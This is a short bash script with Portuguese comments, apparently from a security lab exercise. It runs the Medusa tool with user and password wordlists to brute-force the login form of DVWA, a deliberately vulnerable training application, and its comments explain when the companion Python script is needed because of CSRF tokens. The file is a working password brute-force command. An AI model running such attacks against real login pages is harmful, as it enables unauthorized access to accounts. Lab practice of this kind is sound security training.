#!/usr/bin/env bash
# Alternativa via Medusa puro (modulo web-form) - so funciona bem se o form
# de login NAO tiver token CSRF dinamico (user_token). Se tiver, use o script
# Python 03_dvwa_bruteforce.py, que renova o token a cada tentativa.
#
# Antes de rodar: confirme no "Ver codigo-fonte" de login.php se existe
# <input type="hidden" name="user_token" value="...">. Se existir, este
# comando Medusa provavelmente vai falhar em todas as tentativas (token
# expirado), e voce deve usar o script Python.
#
# Uso: ./03b_dvwa_bruteforce_medusa.sh <IP-alvo>

set -euo pipefail
TARGET="${1:?Uso: $0 <IP-alvo>}"

mkdir -p resultados
medusa -h "$TARGET" \
  -U ../wordlists/usuarios.txt \
  -P ../wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  | tee "resultados/dvwa-bruteforce-medusa.txt"
